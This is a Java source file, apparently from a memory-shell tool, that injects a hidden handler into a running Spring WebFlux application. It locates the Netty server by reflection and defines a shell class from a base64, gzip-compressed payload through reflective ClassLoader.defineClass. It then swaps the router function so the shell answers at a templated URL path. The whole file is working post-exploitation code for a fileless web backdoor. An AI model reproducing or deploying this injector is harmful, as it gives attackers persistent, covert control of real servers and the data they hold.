package com.reajason.javaweb.memshell.injector.springwebflux;

import org.springframework.web.reactive.function.server.*;
import org.springframework.web.reactive.function.server.support.RouterFunctionMapping;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.util.List;
import java.util.Set;
import java.util.zip.GZIPInputStream;

/**
 * @author ReaJason
 * @since 2024/12/25
 */
public class SpringWebFluxHandlerFunctionInjector {

    private static String msg = "";

    public String getUrlPattern() {
        return "{{urlPattern}}";
    }

    public String getClassName() {
        return "{{className}}";
    }

    public String getBase64String() throws IOException {
        return "{{base64Str}}";
    }

    public SpringWebFluxHandlerFunctionInjector() {
        Object webHandler = null;
        try {
            webHandler = getWebHandler();
            Object shell = getShell();
            inject(webHandler, shell);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    public Object getWebHandler() throws Exception {
        Set<Thread> threads = Thread.getAllStackTraces().keySet();
        for (Thread thread : threads) {
            if (thread.getClass().getName().contains("NettyWebServer")) {
                Object nettyWebServer = getFieldValue(thread, "this$0");
                // Spring Boot 2.3+ 的字段名是 handler，2.0 ~ 2.2 是 handlerAdapter
                Object reactorHttpHandlerAdapter = getFieldValue(nettyWebServer, "handler", "handlerAdapter");
                Object httpHandler = getFieldValue(reactorHttpHandlerAdapter, "httpHandler");
                // Boot 2.0 ~ 2.2 的 HttpHandler 是 ServerManager（字段 handler），
                // 2.3+ 是 DelayedInitializationHttpHandler（字段 delegate），
                // 再往下才是 HttpWebHandlerAdapter / ExceptionHandlingWebHandler / FilteringWebHandler
                return findWebHandler(httpHandler, "FilteringWebHandler");
            }
        }
        return null;
    }

    private Object findWebHandler(Object handler, String className) throws Exception {
        while (handler != null) {
            if (handler.getClass().getName().contains(className)) {
                return handler;
            }
            try {
                handler = getFieldValue(handler, "delegate", "handler");
            } catch (NoSuchFieldException e) {
                return null;
            }
        }
        return null;
    }

    private Object getShell() throws Exception {
        ClassLoader classLoader = Thread.currentThread().getContextClassLoader();
        Object interceptor = null;
        try {
            interceptor = classLoader.loadClass(getClassName()).newInstance();
        } catch (Exception e) {
            byte[] clazzByte = gzipDecompress(java.util.Base64.getDecoder().decode(getBase64String()));
            Method defineClass = ClassLoader.class.getDeclaredMethod("defineClass", byte[].class, int.class, int.class);
            defineClass.setAccessible(true);
            Class<?> clazz = (Class<?>) defineClass.invoke(classLoader, clazzByte, 0, clazzByte.length);
            interceptor = clazz.newInstance();
        }
        return interceptor;
    }

    @SuppressWarnings("unchecked")
    public void inject(Object webHandler, Object functionObj) throws Exception {
        Object handler = getFieldValue(webHandler, "delegate");
        List<Object> handlerMappings = (List<Object>) invokeMethod(handler, "getHandlerMappings", null, null);
        RouterFunctionMapping routerFunctionMapping = null;
        for (Object handlerMapping : handlerMappings) {
            if (handlerMapping.getClass().getName().contains("RouterFunctionMapping")) {
                routerFunctionMapping = (RouterFunctionMapping) handlerMapping;
                break;
            }
        }
        RouterFunction<?> routerFunction = routerFunctionMapping.getRouterFunction();
        RouterFunction<ServerResponse> newRouterFunction = RouterFunctions.route(RequestPredicates.path(getUrlPattern()), ((HandlerFunction) functionObj));

        if (routerFunction == null) {
            routerFunction = newRouterFunction;
            changeParser(routerFunction, routerFunctionMapping);
        } else {
            try {
                // 缺陷，没法遍历所有的 RouterFunction 来进行判断，所以一个服务每一次注入都尽量更改 urlPattern
                HandlerFunction<?> handlerFunction = (HandlerFunction<?>) getFieldValue(routerFunction, "handlerFunction");
                if (handlerFunction.getClass().getName().equals(getClassName())) {
                    System.out.println("routerFunction already injected");
                    return;
                }
            } catch (Exception ignored) {
            }
            routerFunction = newRouterFunction.andOther(routerFunction);
        }
        Field field = routerFunctionMapping.getClass().getDeclaredField("routerFunction");
        field.setAccessible(true);
        field.set(routerFunctionMapping, routerFunction);
        System.out.println("routerFunction inject successful");
    }

    private void changeParser(RouterFunction<?> routerFunction, RouterFunctionMapping routerFunctionMapping) {
        try {
            // changeParser / getPathPatternParser 是 Spring 5.3 才有的 API；
            // 5.0 ~ 5.2 的 RequestPredicates.path 直接使用默认 parser，不需要同步
            RouterFunctions.changeParser(routerFunction, routerFunctionMapping.getPathPatternParser());
        } catch (Throwable ignored) {
        }
    }

    @SuppressWarnings("all")
    public static Object invokeMethod(Object obj, String methodName, Class<?>[] paramClazz, Object[] param) throws
            Exception {
        Class<?> clazz = (obj instanceof Class) ? (Class<?>) obj : obj.getClass();
        Method method = null;
        while (clazz != null && method == null) {
            try {
                if (paramClazz == null) {
                    method = clazz.getDeclaredMethod(methodName);
                } else {
                    method = clazz.getDeclaredMethod(methodName, paramClazz);
                }
            } catch (NoSuchMethodException e) {
                clazz = clazz.getSuperclass();
            }
        }
        if (method == null) {
            throw new NoSuchMethodException("Method not found: " + methodName);
        }
        method.setAccessible(true);
        return method.invoke(obj instanceof Class ? null : obj, param);
    }

    @SuppressWarnings("all")
    public static byte[] gzipDecompress(byte[] compressedData) throws IOException {
        try (ByteArrayOutputStream out = new ByteArrayOutputStream();
             GZIPInputStream gzipInputStream = new GZIPInputStream(new ByteArrayInputStream(compressedData))) {
            byte[] buffer = new byte[4096];
            int n;
            while ((n = gzipInputStream.read(buffer)) > 0) {
                out.write(buffer, 0, n);
            }
            return out.toByteArray();
        }
    }

    @SuppressWarnings("all")
    public static Object getFieldValue(Object obj, String... names) throws Exception {
        Class<?> clazz = obj.getClass();
        while (clazz != Object.class) {
            for (String name : names) {
                try {
                    Field field = clazz.getDeclaredField(name);
                    field.setAccessible(true);
                    return field.get(obj);
                } catch (NoSuchFieldException ignored) {
                }
            }
            clazz = clazz.getSuperclass();
        }
        throw new NoSuchFieldException(obj.getClass().getName() + " Field not found: " + java.util.Arrays.toString(names));
    }
}
